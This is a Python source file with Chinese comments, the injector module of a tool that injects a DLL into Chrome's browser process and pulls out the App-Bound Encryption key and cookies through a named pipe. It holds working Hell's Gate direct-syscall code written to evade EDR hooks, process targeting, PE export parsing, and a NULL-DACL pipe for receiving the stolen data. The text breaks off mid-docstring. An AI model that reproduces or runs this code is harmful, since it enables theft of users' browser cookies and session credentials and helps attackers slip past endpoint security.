"""
injector.py — Chrome ABE 注入器核心模块（分离版）
==================================================

本模块负责：
  1. 通过 Hell's Gate 直接系统调用初始化 NtCreateThreadEx
  2. 定位 Chrome 浏览器主进程（Browser Process）
  3. 将 payload_dll.dll 注入到 Chrome 进程
  4. 创建命名管道，接收 Payload 发回的解密密钥和 Cookies 数据

使用方式（由 run.py 调用）：
    from injector import ChromeABEInjector
    injector = ChromeABEInjector(payload_dll_path, pipe_name)
    master_key, cookies_data = injector.run(enc_key)

设计原则：
  - 所有 Windows API 调用均通过 ctypes 完成，无需任何第三方扩展
  - Stage 1 仅加载 DLL（LoadLibraryW）
  - Stage 2 调用 PayloadEntry 执行真正的 ABE 解密逻辑
  - 命名管道使用 NULL DACL，允许低完整性 Chrome 进程连接

依赖：
  - Python 3.8+
  - Windows x64 操作系统
  - 以管理员权限运行

【模块架构图】

    ChromeABEInjector
         │
         ├── init_direct_syscall()      Hell's Gate SSN 解析
         │        └── NtCreateThreadEx  直接 syscall 跳板
         │
         ├── find_chrome_browser_pid()  进程快照枚举
         │
         ├── _create_pipe()             命名管道（NULL DACL）
         │
         ├── _stage1_load_dll()         LoadLibraryW shellcode + NtCreateThreadEx
         │        └── remote shellcode
         │              sub rsp,0x28
         │              call LoadLibraryW
         │              mov [slot], rax
         │              ret
         │
         ├── _stage2_payload_entry()    PayloadEntry + NtCreateThreadEx
         │
         └── _read_pipe_data()          协议解析 [HR][keyLen][key][cookiesLen][data]
"""

import ctypes
import ctypes.wintypes as wt
import os
import struct
import sys
import tempfile
from ctypes import byref, c_void_p

# ──────────────────────────────────────────────────────────────────────────────
# Windows DLL 句柄（进程级单例，模块导入时初始化）
# ──────────────────────────────────────────────────────────────────────────────
k32   = ctypes.windll.kernel32   # kernel32.dll
ntdll = ctypes.windll.ntdll      # ntdll.dll（系统调用入口）
adv32 = ctypes.windll.advapi32   # advapi32.dll（安全描述符相关）


# ──────────────────────────────────────────────────────────────────────────────
# Win32 常量定义
# ──────────────────────────────────────────────────────────────────────────────

# 进程访问权限：PROCESS_ALL_ACCESS
# 包含 PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION |
#         PROCESS_VM_READ | PROCESS_VM_WRITE 等所有权限
PROCESS_ALL_ACCESS     = 0x1F0FFF

# 内存分配方式：MEM_COMMIT | MEM_RESERVE（一步完成）
MEM_COMMIT_RESERVE     = 0x3000

# 内存保护页属性
PAGE_EXECUTE_READWRITE = 0x40   # 可读 + 可写 + 可执行（shellcode 所在页）
PAGE_READWRITE         = 0x04   # 仅可读写（数据所在页，安全性更好）

# 内存释放标志：MEM_RELEASE（释放 VirtualAllocEx 分配的整块）
MEM_RELEASE            = 0x8000

# 命名管道标志
PIPE_ACCESS_INBOUND    = 0x1           # 入站方向（Server 只读取）
FILE_FLAG_OVERLAPPED   = 0x40000000   # 异步 I/O（ConnectNamedPipe 非阻塞）
PIPE_TYPE_BYTE         = 0             # 字节流模式
PIPE_WAIT              = 0             # 同步读写模式

# 管道竞争条件错误码：客户端比 ConnectNamedPipe 调用更早连接
ERROR_PIPE_CONNECTED   = 535


def _vp(addr: int) -> c_void_p:
    """
    将 Python int 包装成 ctypes.c_void_p。

    【必要性】
    ctypes 默认将 Python int 传给 Win32 API 时，可能截断到 32 位。
    c_void_p 明确声明为指针大小（64位系统上 8 字节），保证地址不被截断。

    示例：
        bad : k32.WriteProcessMemory(proc, 0x7FF000001000, ...)  # 可能截断
        good: k32.WriteProcessMemory(proc, _vp(0x7FF000001000), ...)  # 安全
    """
    return c_void_p(addr)


# ══════════════════════════════════════════════════════════════════════════════
# Hell's Gate：直接系统调用初始化
# ══════════════════════════════════════════════════════════════════════════════

def init_direct_syscall():
    """
    实现 Hell's Gate 技术，返回一个可直接执行 NtCreateThreadEx 系统调用
    的 ctypes 可调用对象，绕过 EDR 在 ntdll 用户态函数上安装的 JMP Hook。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Hell's Gate 技术背景】

    现代 EDR（端点检测与响应）工具为了监控敏感的 Windows API 调用，
    会在 ntdll.dll 加载到进程内存后，将 Nt* 函数的开头字节替换为
    JMP 指令，把控制权转交给 EDR 的监控模块。

    例如，正常的 NtCreateThreadEx 在内存中长这样：
        地址 0x7FF8A1234560:
            4C 8B D1    mov r10, rcx         ; 保存第一个参数
            B8 C7 00 00 00  mov eax, 0xC7    ; SSN = 0xC7
            0F 05       syscall              ; 进入内核
            C3          ret                  ; 返回用户态

    被 EDR Hook 后可能变成：
        地址 0x7FF8A1234560:
            E9 xx xx xx xx  jmp <EDR监控代码>  ; Hook！
            ...（后面字节被覆盖）

    Hell's Gate 的解法：
        1. 扫描 ntdll 中 NtCreateThreadEx 的字节码，提取真实 SSN
           （EDR 通常只替换前几字节，SSN 所在的 B8 xx xx 00 00 仍可见）
        2. 手动构建一段"跳板"代码，直接执行 syscall 指令
        3. 完全绕过 EDR 的 JMP Hook

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【SSN（System Service Number）解析方法】

    Intel/AMD CPU 执行 syscall 指令时，从 EAX 读取 SSN，
    然后在内核的 SSDT（System Service Descriptor Table）中查找对应函数。
    SSDT 本质是一个函数指针数组，SSN 就是索引。

    不同 Windows 版本的 NtCreateThreadEx SSN 不同，例如：
        Windows 10 1903:  0xBC
        Windows 10 21H2:  0xC7
        Windows 11 22H2:  0xCF
        Windows 11 24H2:  0xD6（示例，实际值需运行时读取）

    所以必须动态读取，不能硬编码！

    识别 SSN 的特征：
        "mov eax, SSN" 的 x86 操作码 = B8 [4字节小端整数]
        由于 SSN < 0x1000（Windows 最多约 4096 个系统调用），
        4字节中高2字节必然是 00 00。
        因此扫描特征：fn[i]==0xB8 且 fn[i+2]==0x00 且 fn[i+3]==0x00

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【syscall;ret gadget（0F 05 C3）与跳转到 ntdll 的原因】

    我们的跳板代码不直接包含 "0F 05 C3"（syscall;ret），
    而是跳转到 ntdll 内部已有的这段字节序列（称为"gadget"）。

    原因：
    1. 某些 EDR 会扫描所有内存页，寻找 ntdll 之外的 syscall 指令（0F 05），
       在非 ntdll 内存执行 syscall 被视为可疑行为。
    2. 跳到 ntdll 内部执行 syscall，看起来像正常的 ntdll 函数调用，
       减少被基于内存扫描的检测手段发现的风险。

    ntdll 中几乎每个 Nt* 函数末尾都有 "0F 05 C3"，
    扫描 ntdll 的前 5MB 内存找到第一个即可。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Trampoline shellcode 结构详解】

    trampoline（跳板）存放在 VirtualAlloc 分配的可执行内存中：

    偏移  字节           汇编              说明
    +0    4C 8B D1       mov r10, rcx     保存第一个参数到 r10
                                          （syscall 会覆盖 rcx，内核用 r10 访问参数1）
    +3    B8 xx xx 00 00 mov eax, SSN     加载系统调用号
    +8    FF 25 00 00 00 00  jmp [rip+0]  间接跳转到 gadget 地址
                                          （rip+0 的偏移是相对本指令末尾 = +14 处）
    +14   [8字节小端地址]                  gadget 的绝对地址（0F 05 C3 在 ntdll 中的位置）

    执行流：
        Python 调用 NtCreateThreadEx(...)
            → trampoline: mov r10,rcx; mov eax,SSN
            → jmp [gadget_addr]
            → ntdll 内部: syscall（进入内核）
            → ntdll 内部: ret（返回用户态）
            → 回到 Python

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【WINFUNCTYPE 声明：为什么所有句柄用 c_void_p 而非 wt.HANDLE？】

    wt.HANDLE 在 ctypes 内部是 c_void_p，但某些旧版 ctypes 实现中，
    在函数类型声明时 HANDLE 可能被处理为 c_long（32位），
    导致 64 位进程句柄被截断。
    显式使用 c_void_p 确保每个句柄/指针参数都以 8 字节（64位）传递，
    不依赖 ctypes 的内部类型映射行为。

    返回：
        ctypes.WINFUNCTYPE 可调用对象 — 行为等同于 NtCreateThreadEx Win32 API
    """

    # ── 第一步：读取 NtCreateThreadEx 函数开头的机器码字节 ───────────────────
    # ctypes.windll.ntdll.NtCreateThreadEx 是 ntdll 导出的函数，
    # 我们将其地址强制转换为"指向32字节数组的指针"，然后读取内容
    fn = bytes(ctypes.cast(
        ctypes.windll.ntdll.NtCreateThreadEx,      # 函数地址（IntPtr）
        ctypes.POINTER(ctypes.c_byte * 32)         # 视为指向32字节的指针
    ).contents)
    # fn 是函数前 32 字节的 bytes 对象（只读副本）

    # ── 第二步：扫描 B8 xx xx 00 00 模式，提取 SSN ───────────────────────────
    ssn = None
    for i in range(28):   # 扫描前 28 字节（留 4 字节余量防越界）
        # B8 = "mov eax, imm32" 操作码
        # 字节 i+2, i+3 必须为 00（SSN < 0x10000，高两字节为0）
        if fn[i] == 0xB8 and fn[i+2] == 0x00 and fn[i+3] == 0x00:
            # 读取 i+1 处的 16 位小端整数（SSN 的低16位，实际就是完整SSN）
            ssn = struct.unpack_from("<H", fn, i + 1)[0]
            break

    if ssn is None:
        # SSN 提取失败，说明 EDR 已经用 JMP Hook 覆盖了函数开头
        # 进阶技术（本代码未实现）：
        #   - Halo's Gate：找相邻的未被 Hook 的 Nt 函数推算 SSN
        #   - 从磁盘读取 ntdll.dll 文件（未被 Hook）提取 SSN
        raise RuntimeError(
            "NtCreateThreadEx SSN 提取失败\n"
            "原因：ntdll 中的函数字节码可能被 EDR Hook 覆盖\n"
            "解决方案：尝试从磁盘读取 ntdll 或使用 Halo's Gate 技术"
        )

    # ── 第三步：在 ntdll 内存中搜索 syscall;ret gadget (0F 05 C3) ─────────────
    # 获取 ntdll.dll 的内存加载基址
    # ctypes.windll.ntdll._handle 是 LoadLibrary 返回的 HMODULE（本质就是基址）
    ntdll_base = ctypes.cast(
        ctypes.windll.ntdll._handle,
        ctypes.c_void_p
    ).value

    gadget_addr = None
    # 扫描 ntdll 前 5MB（0x500000 字节），寻找 0F 05 C3 字节序列
    for i in range(0x500000):
        # from_address 直接读取物理内存（不需要复制），高效
        chunk = (ctypes.c_byte * 3).from_address(ntdll_base + i)
        if bytes(chunk) == b'\x0f\x05\xc3':
            gadget_addr = ntdll_base + i
            break

    if not gadget_addr:
        raise RuntimeError(
            "在 ntdll 中未找到 syscall;ret gadget\n"
            "这种情况极少发生，可能是 ntdll 被严重修改"
        )

    # ── 第四步：构建跳板（trampoline）字节码 ──────────────────────────────────
    stub = bytearray()

    # 指令1：mov r10, rcx (3 字节: 4C 8B D1)
    # Windows x64 系统调用约定：syscall 前必须将 rcx 复制到 r10
    # 因为 syscall 指令会把用户态 rip 保存到 rcx（用于 sysret 返回），
    # 所以内核通过 r10 来获取用户传入的第一个参数
    stub += b'\x4c\x8b\xd1'

    # 指令2：mov eax, SSN (5 字节: B8 + 4字节小端)
    # 将系统调用号装入 eax
    stub += b'\xb8' + struct.pack('<I', ssn)

    # 指令3：jmp [rip+0] (6 字节: FF 25 00 00 00 00)
    # x64 RIP 相对间接跳转：
    #   FF 25 = JMP QWORD PTR [RIP + disp32]
    #   disp32 = 0x00000000 意味着跳到 rip+0 处读取地址
    #   执行此指令后，rip 指向紧随 "FF 25 00 00 00 00" 之后的位置，
    #   即 +14 偏移处（就是我们接下来写入的8字节 gadget 地址）
    stub += b'\xff\x25\x00\x00\x00\x00'

    # 紧随 jmp 指令的 8 字节：gadget 的绝对地址（小端序 64 位）
    stub += struct.pack('<Q', gadget_addr)

    # ── 第五步：将跳板复制到可执行内存页 ─────────────────────────────────────
    # 必须是 PAGE_EXECUTE_READWRITE，否则 CPU 拒绝执行（NX 保护）
    k32.VirtualAlloc.restype = ctypes.c_void_p   # 返回值是指针，声明为 c_void_p
    trampoline_mem = k32.VirtualAlloc(
        None,               # 让系统选择合适地址
        len(stub),          # 分配恰好够用的内存
        MEM_COMMIT_RESERVE, # 立即提交物理页面
        PAGE_EXECUTE_READWRITE  # 可执行！
    )
    if not trampoline_mem:
        raise RuntimeError(f"VirtualAlloc（trampoline）失败，错误码：{k32.GetLastError()}")

    # 将字节码写入可执行内存
    ctypes.memmove(trampoline_mem, bytes(stub), len(stub))

    # ── 第六步：用 WINFUNCTYPE 包装为 ctypes 可调用对象 ───────────────────────
    #
    # NtCreateThreadEx 完整签名（Windows 内核 NT API）：
    #
    #   NTSTATUS NtCreateThreadEx(
    #       OUT PHANDLE             ThreadHandle,      // 输出：新线程句柄
    #       IN  ACCESS_MASK         DesiredAccess,     // 访问权限掩码
    #       IN  POBJECT_ATTRIBUTES  ObjectAttributes,  // 对象属性（通常NULL）
    #       IN  HANDLE              ProcessHandle,     // 目标进程句柄
    #       IN  PVOID               StartRoutine,      // 线程入口地址
    #       IN  PVOID               Argument,          // 传给线程函数的参数
    #       IN  ULONG               CreateFlags,       // 0=立即运行, 1=挂起
    #       IN  SIZE_T              ZeroBits,          // 虚拟地址约束（通常0）
    #       IN  SIZE_T              StackSize,         // 线程栈大小（0=默认）
    #       IN  SIZE_T              MaximumStackSize,  // 最大栈（0=默认）
    #       IN  PPS_ATTRIBUTE_LIST  AttributeList      // 扩展属性（通常NULL）
    #   );
    #
    #   返回：NTSTATUS（0 = STATUS_SUCCESS）
    NtCreateThreadEx_fn = ctypes.WINFUNCTYPE(
        ctypes.c_long,       # 返回值：NTSTATUS（有符号32位整数）
        c_void_p,            # [1] ThreadHandle    (PHANDLE，输出参数)
        wt.DWORD,            # [2] DesiredAccess   (ACCESS_MASK)
        c_void_p,            # [3] ObjectAttributes (POBJECT_ATTRIBUTES，通常NULL)
        c_void_p,            # [4] ProcessHandle   (HANDLE)
        c_void_p,            # [5] StartRoutine    (PVOID，线程入口地址)
        c_void_p,            # [6] Argument        (PVOID，线程参数)
        wt.ULONG,            # [7] CreateFlags     (ULONG，0=立即运行)
        ctypes.c_size_t,     # [8] ZeroBits        (SIZE_T)
        ctypes.c_size_t,     # [9] StackSize       (SIZE_T)
        ctypes.c_size_t,     # [10] MaximumStackSize (SIZE_T)
        c_void_p,            # [11] AttributeList  (PPS_ATTRIBUTE_LIST，通常NULL)
    )(trampoline_mem)        # 使用跳板地址初始化函数对象

    print(f"[+] NtCreateThreadEx SSN=0x{ssn:04X}, gadget=0x{gadget_addr:016X}")
    return NtCreateThreadEx_fn


# ══════════════════════════════════════════════════════════════════════════════
# Chrome 浏览器主进程定位
# ══════════════════════════════════════════════════════════════════════════════

def find_chrome_browser_pid() -> int:
    """
    枚举系统所有进程，找到 Chrome 浏览器主进程（Browser Process）的 PID。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Chrome 多进程架构：为何存在多个 chrome.exe？】

    Chrome 基于 Chromium 的多进程架构，将不同功能隔离到独立进程：

    进程类型          父进程           功能                    是否有 IElevator 权限
    Browser Process  explorer.exe 等  管理所有子进程、UI        是（这是我们的目标）
    Renderer Process Browser Process  渲染网页（沙盒隔离）      否
    GPU Process      Browser Process  GPU 加速渲染              否
    Network Process  Browser Process  网络请求                  否
    Utility Process  Browser Process  各种辅助功能              否
    Extension Process Browser Process 浏览器扩展                否

    沙盒原则：子进程（Renderer 等）运行在严格的沙盒中，
    没有访问文件系统、注册表的权限，也无法调用 COM 服务。
    所以只有 Browser Process 能够调用 IElevator2::DecryptData。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【识别算法：为什么"父进程不是 chrome.exe"就是 Browser Process？】

    进程树示意：
        explorer.exe (PID 1234)
            └─ chrome.exe (PID 5000) ← Browser Process（父=1234，非chrome）
                ├─ chrome.exe (PID 5001) ← Renderer（父=5000，是chrome）
                ├─ chrome.exe (PID 5002) ← GPU（父=5000，是chrome）
                └─ chrome.exe (PID 5003) ← Network（父=5000，是chrome）

    Browser Process 由用户（或 Explorer）启动，父进程是非 Chrome 进程。
    所有子进程由 Browser Process 启动，父进程是 Browser Process（chrome.exe）。
    因此：父进程 PID 不在 chrome.exe 列表中的，就是 Browser Process。

    注意：Chrome 有时会重启自身（更新后），可能出现 chrome→chrome 的父子关系，
    但这种情况下旧 chrome（父）已经退出，不在活跃列表中，算法仍然正确。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【使用 Toolhelp32 API 枚举进程】

    CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
        创建当前所有进程的"快照"，返回快照句柄。
        快照是一次性的静态副本，枚举期间进程列表不会变化。

    Process32FirstW / Process32NextW
        遍历快照中的每个进程条目（PROCESSENTRY32W 结构）。
        W 后缀 = Unicode 版本，szExeFile 是 wchar_t[260]。

    返回：Browser Process 的 PID；如果 Chrome 未运行则返回 0
    """

    # 定义 PROCESSENTRY32W 结构体（与 Windows SDK 中完全对应）
    class PE32W(ctypes.Structure):
        _fields_ = [
            ("dwSize",              wt.DWORD),          # 结构体大小（调用前必须设置）
            ("cntUsage",            wt.DWORD),          # 引用计数（已废弃）
            ("th32ProcessID",       wt.DWORD),          # 进程 PID
            ("th32DefaultHeapID",   ctypes.c_size_t),   # 默认堆（已废弃）
            ("th32ModuleID",        wt.DWORD),          # 模块 ID（已废弃）
            ("cntThreads",          wt.DWORD),          # 进程的线程数量
            ("th32ParentProcessID", wt.DWORD),          # 父进程 PID ← 关键字段
            ("pcPriClassBase",      ctypes.c_long),     # 基础优先级
            ("dwFlags",             wt.DWORD),          # 标志（保留，通常0）
            ("szExeFile",           ctypes.c_wchar * 260),  # 可执行文件名（不含路径）
        ]

    # TH32CS_SNAPPROCESS = 0x2：只快照进程，不包括模块、线程等
    snap = k32.CreateToolhelp32Snapshot(0x2, 0)
    if snap == wt.HANDLE(-1).value:
        # INVALID_HANDLE_VALUE 表示快照创建失败
        return 0

    entry = PE32W()
    entry.dwSize = ctypes.sizeof(PE32W)   # 必须初始化 dwSize，否则 API 失败

    all_procs   = {}   # PID → 父PID 的完整映射（涵盖所有进程）
    chrome_pids = []   # 所有名为 "chrome.exe" 的进程 PID（活跃列表）

    # 遍历所有进程条目
    if k32.Process32FirstW(snap, byref(entry)):
        while True:
            # 记录 PID 和父 PID 的对应关系
            all_procs[entry.th32ProcessID] = entry.th32ParentProcessID

            # 不区分大小写匹配 chrome.exe
            if entry.szExeFile.lower() == "chrome.exe":
                chrome_pids.append(entry.th32ProcessID)

            # 尝试移动到下一个条目；返回 0（False）表示枚举结束
            if not k32.Process32NextW(snap, byref(entry)):
                break

    k32.CloseHandle(snap)   # 释放快照句柄，避免句柄泄漏

    # 找到 Browser Process：
    # 遍历所有 chrome PID，查找父 PID 不在 chrome_pids 集合中的那个
    chrome_set = set(chrome_pids)   # 转为 set 加速查找
    for pid in chrome_pids:
        ppid = all_procs.get(pid, 0)
        if ppid not in chrome_set:
            # 父进程不是 chrome.exe，这个就是 Browser Process
            return pid

    # 兜底：如果无法区分（极罕见情况），返回第一个 chrome
    return chrome_pids[0] if chrome_pids else 0


# ══════════════════════════════════════════════════════════════════════════════
# PE 文件解析：获取导出函数的 RVA
# ══════════════════════════════════════════════════════════════════════════════

def get_export_rva(dll_data: bytes, func_name: str) -> int:
    """
    纯 Python 解析 PE 文件格式，从导出表中找到指定函数的 RVA。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么不用 GetProcAddress？】

    GetProcAddress(hModule, "PayloadEntry") 只能查询当前进程中已加载 DLL，
    返回的是当前进程地址空间内的地址。

    我们需要的是 Chrome 进程中 DLL 的函数地址，计算方式为：
        函数地址 = Chrome 进程中 DLL 基址(hModule) + 函数 RVA

    RVA（Relative Virtual Address）是相对于 DLL 基址的偏移，
    在 DLL 磁盘文件中固定不变，可以从文件直接解析。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【PE 文件格式总览（64位 PE32+）】

    字节偏移     内容
    0x0000      DOS Header (64字节)
                  +0x00: MZ 签名 (5A 4D)
                  +0x3C: e_lfanew → PE Header 偏移
    e_lfanew    PE Header
                  +0x00: PE 签名 (50 45 00 00 = "PE\0\0")
                  +0x04: COFF File Header (20字节)
                            +0x02: NumberOfSections (节数量)
                            +0x10: SizeOfOptionalHeader
                  +0x18: Optional Header (PE32+ = 240字节)
                            +0x00: Magic = 0x20B (PE32+)
                            +0x70: DataDirectory[0] = Export Directory
                                     +0x00: VirtualAddress (RVA)
                                     +0x04: Size
                  +0x18+SizeOfOptionalHeader: Section Table
                      每个节头 40 字节（IMAGE_SECTION_HEADER）

    注意：Optional Header 中 DataDirectory[0] 在 PE32+ 中的偏移是 +0x70 = 112
    即从 e_lfanew+0x18+0x70 = e_lfanew+0x88 处读取 ExportDir.VirtualAddress

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【RVA → 文件偏移 转换原理】

    PE 文件在磁盘上，各节按 FileAlignment（通常512字节）对齐。
    PE 文件加载到内存后，各节按 SectionAlignment（通常4096字节=页大小）对齐。
    因此，磁盘上的布局和内存中的布局不同，必须通过节表转换。

    Section Header 中：
        VirtualAddress    = 节在内存中的起始 RVA（相对 DLL 基址）
        VirtualSize       = 节的内存大小
        PointerToRawData  = 节在文件中的起始偏移

    公式：
        if VirtualAddress <= RVA < VirtualAddress + VirtualSize:
            FileOffset = PointerToRawData + (RVA - VirtualAddress)

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【导出表（IMAGE_EXPORT_DIRECTORY）查找算法】

    结构偏移    字段名               含义
    +0x18       NumberOfNames        按名字导出的函数数量
    +0x1C       AddressOfFunctions   函数地址数组 RVA（RVA → RVA of function）
    +0x20       AddressOfNames       函数名字数组 RVA（RVA → RVA of name string）
    +0x24       AddressOfNameOrdinals 序号数组 RVA（Word array，name[i]对应ordinal[i]）

    查找 "PayloadEntry" 的步骤：
        for i in 0..NumberOfNames-1:
            name_rva = AddressOfNames[i]
            if string_at(name_rva) == "PayloadEntry":
                ordinal = AddressOfNameOrdinals[i]
                func_rva = AddressOfFunctions[ordinal]
                return func_rva

    参数：
        dll_data  — DLL 磁盘文件的原始字节数据（二进制读取）
        func_name — 要查找的导出函数名（ASCII 字符串）

    返回：
        int — 函数的 RVA（未找到或解析失败返回 0）
    """

    # ── 验证 DOS MZ 签名 ───────────────────────────────────────────────────────
    # PE 文件的第一个字段是 IMAGE_DOS_HEADER.e_magic，值为 0x5A4D（"MZ"）
    dos_magic, = struct.unpack_from("<H", dll_data, 0)
    if dos_magic != 0x5A4D:
        return 0  # 不是 PE 文件

    # ── 读取 e_lfanew：PE Header 的文件偏移 ───────────────────────────────────
    # IMAGE_DOS_HEADER.e_lfanew 在偏移 0x3C 处（60字节处）
    e_lfanew, = struct.unpack_from("<I", dll_data, 60)

    # ── 验证 PE 签名 "PE\0\0" (0x4550) ────────────────────────────────────────
    pe_magic, = struct.unpack_from("<I", dll_data, e_lfanew)
    if pe_magic != 0x4550:
        return 0  # 不是合法 PE

    # ── 从 COFF File Header 读取节数量和 Optional Header 大小 ─────────────────
    # COFF Header 位于 PE Signature(4字节) 之后，即 e_lfanew+4
    # NumberOfSections 在 COFF Header +2
    # SizeOfOptionalHeader 在 COFF Header +16
    num_sections, = struct.unpack_from("<H", dll_data, e_lfanew + 4 + 2)
    opt_hdr_size,  = struct.unpack_from("<H", dll_data, e_lfanew + 4 + 16)

    # ── 从 Optional Header 读取导出目录的 RVA ─────────────────────────────────
    # Optional Header 位于 e_lfanew+4+20 = e_lfanew+24
    # Data Directory[0] (Export Directory) 的 VirtualAddress 在 Optional Header +0x70 = +112
    export_dir_rva, = struct.unpack_from("<I", dll_data, e_lfanew + 24 + 112)
    if not export_dir_rva:
        return 0  # 该 DLL 没有导出表

    # ── Section Table 起始位置 ────────────────────────────────────────────────
    # Section Table 紧跟在 Optional Header 之后
    section_table_off = e_lfanew + 24 + opt_hdr_size

    # ── 内部辅助：RVA → 文件偏移 ──────────────────────────────────────────────
    def rva_to_file_offset(rva: int) -> int:
        """
        将 RVA（相对虚拟地址）转换为文件中的实际偏移量。
        遍历所有节，找到包含此 RVA 的节，计算文件偏移。
        """
        for section_idx in range(num_sections):
            # 每个 IMAGE_SECTION_HEADER 占 40 字节
            sh_off = section_table_off + section_idx * 40
            # 读取：VirtualAddress(+12), VirtualSize(+16), PointerToRawData(+20)
            virt_addr, virt_size, raw_off = struct.unpack_from(
                "<III", dll_data, sh_off + 12
            )
            if virt_addr <= rva < virt_addr + virt_size:
                return raw_off + (rva - virt_addr)
        return 0  # RVA 不在任何节内

    # ── 将导出目录 RVA 转换为文件偏移 ─────────────────────────────────────────
    export_dir_off = rva_to_file_offset(export_dir_rva)
    if not export_dir_off:
        return 0

    # ── 读取 IMAGE_EXPORT_DIRECTORY 的关键字段 ────────────────────────────────
    # +0x18 = 24: NumberOfNames
    # +0x1C = 28: AddressOfFunctions
    # +0x20 = 32: AddressOfNames
    # +0x24 = 36: AddressOfNameOrdinals
    num_names,  = struct.unpack_from("<I", dll_data, export_dir_off + 24)
    funcs_rva,  = struct.unpack_from("<I", dll_data, export_dir_off + 28)
    names_rva,  = struct.unpack_from("<I", dll_data, export_dir_off + 32)
    ords_rva,   = struct.unpack_from("<I", dll_data, export_dir_off + 36)

    # 目标函数名的字节串（ASCII，用于逐字节比较）
    target_bytes = func_name.encode("ascii") + b'\x00'  # 加 null 终止符

    # ── 遍历按名字导出的函数列表 ──────────────────────────────────────────────
    names_file_off = rva_to_file_offset(names_rva)  # AddressOfNames 数组的文件偏移
    ords_file_off  = rva_to_file_offset(ords_rva)   # AddressOfNameOrdinals 的文件偏移
    funcs_file_off = rva_to_file_offset(funcs_rva)  # AddressOfFunctions 的文件偏移

    for i in range(num_names):
        # AddressOfNames[i] 是第 i 个函数名字符串的 RVA（4字节）
        name_rva, = struct.unpack_from("<I", dll_data, names_file_off + i * 4)
        name_off  = rva_to_file_offset(name_rva)   # 转为文件偏移

        # 读取函数名（取目标长度+1个字节，包含null）
        candidate = dll_data[name_off : name_off + len(target_bytes)]
        if candidate == target_bytes:
            # 名字匹配！读取对应的序号（WORD，2字节）
            ordinal, = struct.unpack_from("<H", dll_data, ords_file_off + i * 2)
            # 用序号索引函数地址表，获取函数的 RVA
            func_rva, = struct.unpack_from("<I", dll_data, funcs_file_off + ordinal * 4)
            return func_rva

    return 0  # 函数名不在导出表中


# ══════════════════════════════════════════════════════════════════════════════
# 创建命名管道（NULL DACL 允许低权限进程连接）
# ══════════════════════════════════════════════════════════════════════════════

def create_null_dacl_pipe(pipe_name: str):
    """
    创建一个带有 NULL DACL 安全描述符的命名管道，使得低完整性级别的
    Chrome 进程能够连接到由高完整性（管理员）Python 进程创建的管道。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么需要 NULL DACL？】

    Windows 完整性机制（Mandatory Integrity Control）规定：
    低完整性进程无法访问高完整性进程创建的对象（默认行为）。

    ┌───────────────────────────────────────────────────────────┐
    │  Python 进程：以管理员运行 → 高完整性级别（High IL）        │
    │  Chrome 进程：普通用户启动  → 中完整性级别（Medium IL）     │
    │  Chrome 沙盒子进程：低完整性级别（Low IL）                  │
    └───────────────────────────────────────────────────────────┘

    如果不设置 NULL DACL，Chrome 连接管道时会收到 ERROR_ACCESS_DENIED。
    NULL DACL（Discretionary Access Control List 为 NULL）表示：
    "允许所有人访问此对象，不设置任何访问限制"。

    【NULL DACL 与空 DACL 的区别】
    - NULL DACL  (pDacl=NULL, bDaclPresent=TRUE)  → 所有人都可访问
    - 空  DACL   (pDacl=指向空列表, bDaclPresent=TRUE) → 拒绝所有人访问
    - 无 DACL   (bDaclPresent=FALSE)              → 仍使用默认权限

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【FILE_FLAG_OVERLAPPED 的作用】

    ConnectNamedPipe 在同步模式下会阻塞当前线程，直到客户端连接。
    如果 Chrome DLL 出现问题（崩溃、挂起），Python 进程会永久卡死。

    使用 FILE_FLAG_OVERLAPPED（异步 I/O 模式）后：
        ConnectNamedPipe 立即返回（非阻塞）
        传入 OVERLAPPED 结构（含事件句柄）
        客户端连接时，事件被置为 signaled
        主线程用 WaitForSingleObject(event, timeout_ms) 带超时等待
    这样即使 DLL 失败，Python 进程也能在超时后继续执行并报错。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【ERROR_PIPE_CONNECTED 竞争条件详解】

    问题：Stage 2（NtCreateThreadEx → PayloadEntry）在我们调用
    ConnectNamedPipe 之前就连上了管道怎么办？

    时序（正常情况）：
        Python: CreateNamedPipe ──→ hPipe
        Python: NtCreateThreadEx → PayloadEntry 线程
        Python: ConnectNamedPipe ─→ 等待...
        Chrome: ConnectFile(pipe_name) → 连接成功
        Python: WaitForSingleObject → 返回0（成功）

    竞争情况（DLL 很快连接）：
        Python: CreateNamedPipe ──→ hPipe
        Python: NtCreateThreadEx → PayloadEntry 线程
        Chrome: ConnectFile(pipe_name) → 管道已有客户端！
        Python: ConnectNamedPipe ─→ 立即返回，GetLastError() = 535
        （ERROR_PIPE_CONNECTED：客户端已经在等待了）

